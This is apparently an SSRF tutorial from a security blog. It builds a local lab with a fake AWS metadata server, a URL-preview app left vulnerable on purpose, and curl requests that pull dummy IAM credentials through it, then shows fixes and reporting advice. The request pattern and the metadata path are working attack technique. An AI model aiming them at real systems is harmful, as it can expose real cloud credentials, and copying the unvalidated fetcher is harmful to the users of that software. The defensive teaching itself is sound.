---
title: "SSRF Attacks: How Cloud Metadata Can Expose Credentials"
seo_title: "SSRF Cloud Metadata Security Testing"
description: "Understand SSRF and cloud metadata exposure with a local fake-credential lab, safe URL-fetch testing guidance and defenses against private-network requests."
focus_keyword: "SSRF cloud metadata credentials"
category: Cloud Security
difficulty: Easy
date: 2026-12-02T09:46:00.000+05:30
---
SSRF (server-side request forgery) occurs when a server fetches a user-controlled URL without properly restricting where the request can go. A vulnerable link-preview, webhook tester or image-import feature may be tricked into reaching internal services that an external user cannot access directly.

This guide focuses on cloud metadata exposure. You will build a local-only vulnerable URL fetcher, use a simulated metadata endpoint with fake credentials, and then apply destination-validation and network-egress defenses. The lab does not access a real cloud account or retrieve real credentials.

Historical context: In the 2019 Capital One intrusion, the U.S. Department of Justice complaint described a misconfigured web application firewall that enabled access to a server and security credentials associated with a cloud role. The case is often discussed alongside SSRF and cloud-metadata risks; this local lab does not recreate that incident. [Read the DOJ case summary](https://www.justice.gov/usao-wdwa/united-states-v-paige-thompson).
> **Rule:** everything below runs on your own computer. Do not point any of these techniques at a real website unless cloud/infrastructure testing is explicitly allowed by that program's scope.

## Research brief

- **Problem:** A server-side URL-fetching feature may allow a user-controlled destination to reach internal services that should not be exposed through that feature.
- **Hypothesis:** If destination validation and network egress controls are missing, a URL-fetching endpoint may retrieve internal-only resources, including a simulated cloud metadata endpoint.
- **Scope:** The article's demonstration uses a local lab and fake credentials. Do not direct these requests at real infrastructure unless the program explicitly authorizes that testing.
- **Validation signal:** Show that the local vulnerable fetcher can reach the simulated internal endpoint, then repeat after the destination and network protections are applied.
- **Expected security property:** The application should restrict destinations, block loopback/link-local/private and other disallowed address ranges as appropriate, validate resolved addresses and redirects, and apply network-level egress controls.


## First, what is SSRF?

**SSRF** stands for **Server-Side Request Forgery**. In plain words: it's when a website feature makes a web request *on your behalf*, and you can control, fully or partly, *where that request goes*.

Common features that do this:
- "Enter a URL to preview a link" (like pasting a link in Slack and seeing a thumbnail)
- "Import your profile picture from a URL"
- Webhook testers, PDF generators, screenshot tools

Normally this feature fetches `http://some-public-website.com`. The bug happens when nothing stops you from making it fetch an **internal** address instead, one that only the server itself is supposed to be able to reach.

## What is the "cloud metadata service"? (This is the part most guides skip)

When an app runs on a cloud server (AWS, Azure, GCP), the cloud provider gives that server a special, invisible address it can call to ask "who am I, and what am I allowed to do?" On AWS, that address is literally:

```text
http://169.254.169.254/latest/meta-data/
```

Calling it returns temporary, real, working **cloud credentials** for whatever role that server was given, keys that can read databases, S3 buckets, or anything else that role is allowed to touch. This address is only ever supposed to be reachable **from inside that one server**. It's not supposed to be reachable from the internet, and it's definitely not supposed to be reachable through some unrelated feature like a link preview.

That's exactly what SSRF breaks.

## Part 1: Build the lab and steal fake credentials

We'll simulate three things: a pretend cloud metadata service, a normal external website, and the vulnerable feature that connects to both.

### Step 1: The pretend metadata service

Save as `metadata_server.py`. This stands in for `169.254.169.254`:

```python
import json
from http.server import BaseHTTPRequestHandler, HTTPServer

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/latest/meta-data/iam/security-credentials/":
            body = b"app-server-role\n"
        elif self.path == "/latest/meta-data/iam/security-credentials/app-server-role":
            body = json.dumps({
                "AccessKeyId": "AKIAFAKEEXAMPLE123",
                "SecretAccessKey": "wJalrFAKEsecretKEYEXAMPLE/K7MDENG",
                "Token": "FAKE.SESSION.TOKEN.EXAMPLE",
                "Expiration": "2026-12-02T23:59:59Z"
            }).encode() + b"\n"
        else:
            self.send_response(404); self.end_headers(); return
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a): pass

HTTPServer(("127.0.0.1", 8007), H).serve_forever()
```

### Step 2: A normal public website, to prove legit use still works

Save as `external_site.py`:

```python
from http.server import BaseHTTPRequestHandler, HTTPServer

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        body = b"<html><title>Someone's Blog Post</title><body>Hello world</body></html>\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a): pass

HTTPServer(("127.0.0.1", 8009), H).serve_forever()
```

### Step 3: The vulnerable "fetch a URL" feature

This is the app a real company might build, a "paste a link, see a preview" feature. Save as `vulnerable_app.py`:

```python
import os, json, ipaddress
from urllib.parse import urlparse, unquote
from urllib.request import urlopen
from http.server import BaseHTTPRequestHandler, HTTPServer

FIXED = os.environ.get("FIXED") == "1"
BLOCKED_TARGETS = {("127.0.0.1", 8007), ("169.254.169.254", 80)}

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/fetch-preview"):
            qs = self.path.split("?", 1)[1] if "?" in self.path else ""
            params = dict(p.split("=", 1) for p in qs.split("&") if "=" in p)
            target = unquote(params.get("url", ""))
            parsed = urlparse(target)
            host = parsed.hostname or ""
            port = parsed.port or (443 if parsed.scheme == "https" else 80)

            if FIXED and ((host, port) in BLOCKED_TARGETS or host == "169.254.169.254"):
                msg = json.dumps({"error": "that URL points to an internal address, blocked"}).encode()
                self.send_response(403)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(msg)))
                self.end_headers()
                self.wfile.write(msg)
                return

            try:
                data = urlopen(target, timeout=3).read()
            except Exception as e:
                data = f"fetch failed: {e}".encode()

            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return
        self.send_response(404); self.end_headers()
    def log_message(self, *a): pass

HTTPServer(("127.0.0.1", 8008), H).serve_forever()
```

**A note on the lab's setup:** in a real company, the metadata service lives at the special address `169.254.169.254`, completely separate from the public internet. Since this entire lab runs on one laptop, we can't recreate two physically separate networks, so we use a second local port (`8007`) to represent "the internal-only service" and a third port (`8009`) to represent "a normal public website." The lesson is identical either way: **can this feature be pointed at something it shouldn't reach?**

Run all three:

```bash
python3 metadata_server.py &
python3 external_site.py &
python3 vulnerable_app.py
```

### Step 4: Use it normally first

```bash
curl -s "http://127.0.0.1:8008/fetch-preview?url=http://127.0.0.1:8009/"
```

```text
<html><title>Someone's Blog Post</title><body>Hello world</body></html>
```

Totally normal, this is what the feature is meant to do, fetch a page and show it.

### Step 5: Point it at the metadata service instead

```bash
curl -s "http://127.0.0.1:8008/fetch-preview?url=http://127.0.0.1:8007/latest/meta-data/iam/security-credentials/"
```

```text
app-server-role
```

The "link preview" feature just told us the name of the server's cloud role. Now ask for the credentials for that exact role:

```bash
curl -s "http://127.0.0.1:8008/fetch-preview?url=http://127.0.0.1:8007/latest/meta-data/iam/security-credentials/app-server-role"
```

```text
{"AccessKeyId": "AKIAFAKEEXAMPLE123", "SecretAccessKey": "wJalrFAKEsecretKEYEXAMPLE/K7MDENG", "Token": "FAKE.SESSION.TOKEN.EXAMPLE", "Expiration": "2026-12-02T23:59:59Z"}
```

Stop and notice what just happened: a feature meant to "preview a link" just handed over real, usable cloud credentials, taken from inside the server itself. In a real breach, an attacker would take these keys and use them with the normal AWS command-line tool, from their own computer, to read whatever that role has access to. No password was guessed. No code was injected. **A URL field was simply pointed somewhere it shouldn't have been able to reach.**

### Step 6: See the fix

```bash
FIXED=1 python3 vulnerable_app.py
```

Normal use still works exactly the same:

```bash
curl -s "http://127.0.0.1:8008/fetch-preview?url=http://127.0.0.1:8009/"
```

```text
<html><title>Someone's Blog Post</title><body>Hello world</body></html>
```

But the metadata trick is now blocked:

```bash
curl -i "http://127.0.0.1:8008/fetch-preview?url=http://127.0.0.1:8007/latest/meta-data/iam/security-credentials/app-server-role"
```

```text
HTTP/1.0 403 Forbidden
{"error": "that URL points to an internal address, blocked"}
```

**What a real fix looks like** (more complete than our simplified lab check):

```python
def is_private_ip(host):
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except Exception:
        return False
```

A production fix blocks the *entire* private and link-local address range (`127.0.0.0/8`, `10.0.0.0/8`, `169.254.0.0/16`, and others), not just one specific address, because an attacker who finds the direct IP blocked will simply try another internal address, or a DNS name that resolves to one. Modern cloud providers also added a second layer of defense: AWS's **IMDSv2** requires a special header and a short-lived token to even talk to the metadata service, which blocks most SSRF payloads automatically, but only if the application is configured to require it.

## Part 2: How to look for this on a real program (legally)

You should never try to reach another company's actual internal infrastructure. But you can safely look for the **shape of the bug** on any program that explicitly allows testing URL-based features:

1. Find every feature that takes a URL as input: link previews, "import from URL," webhook test buttons, PDF/screenshot generators, "fetch my avatar from this link."
2. Try pointing it at `http://127.0.0.1` and `http://localhost` with a few common ports (`80`, `8080`, `3000`). Does the response change, or take noticeably longer, compared to a clearly invalid address? That timing or error difference is often the first clue that *some* internal request happened, even if you can't see its content.
3. If the app is cloud-hosted (most are) and the feature lets you reach internal addresses at all, that alone, even without reading metadata, is a reportable finding: it proves the server will make requests to places it shouldn't.
4. Never attempt to actually reach `169.254.169.254` or read metadata/credentials on a real target unless the program's scope explicitly says cloud infrastructure and SSRF-to-metadata testing is allowed. Reaching it on someone else's real infrastructure, even accidentally, can expose real secrets you are not authorized to see.

## What a good report looks like

1. **Title:** SSRF in the link preview feature allows requests to internal/private addresses.
2. **Steps:** submit a URL pointing to `127.0.0.1` or another internal address, observe the server fetches it and returns the response.
3. **Impact:** on cloud infrastructure, this can be escalated to read the cloud metadata service and obtain temporary credentials, explain this as a possibility even if you don't test it directly, rather than actually extracting real secrets.
4. **Evidence:** the request and response showing an internal address was reached.
5. **Fix:** block all requests to private, loopback, and link-local IP ranges server-side; use an allowlist of permitted destinations where possible; enable IMDSv2 (or the cloud provider's equivalent) so the metadata service itself requires an extra token.

## Evidence to preserve

For an approved lab or explicitly in-scope test, record:

- The exact URL submitted to the fetch feature, with sensitive query values redacted.
- The request and response showing the application made a server-side request to the controlled internal test service.
- The controlled service's access log and a timestamp that correlate with the test.
- The response status, relevant headers and any error behaviour, without copying secrets or unrelated internal data.

A timing difference alone is only a lead. Do not access real cloud metadata or credentials unless the program explicitly authorizes that exact test.

## Remediation checklist

- Prefer an allowlist of required schemes, hostnames and ports; reject arbitrary destinations when the feature does not need them.
- Resolve hostnames and validate every resulting IPv4 and IPv6 address against loopback, private, link-local, multicast and other prohibited ranges.
- Re-check destinations after redirects and DNS resolution to reduce redirect and DNS-rebinding bypasses.
- Enforce outbound network controls so application workloads cannot reach sensitive internal services by default.
- Protect cloud metadata endpoints with the provider's recommended controls, such as IMDSv2 where applicable, and use least-privilege workload identities.
- Return safe errors and avoid reflecting internal response bodies to users.

## Takeaway

SSRF isn't about breaking into a server from the outside, it's about tricking a server into making a request **for you**, to somewhere it was never meant to reach. The most ordinary-looking feature, a box that just takes a URL, is often the exact feature that has never been tested this way.

## Related HackLogs Research

- [The Two Keys That Broke the Cloud: Polymorphic API Key Confusion](https://hacklogs.com/two-keys/) — Examine cloud API authentication and conflicting credential signals.
- [Kestra Webhook Enumeration: How Error Messages Exposed Internal Workflows](https://hacklogs.com/open-url/) — Explore how exposed application behaviour can reveal internal information.
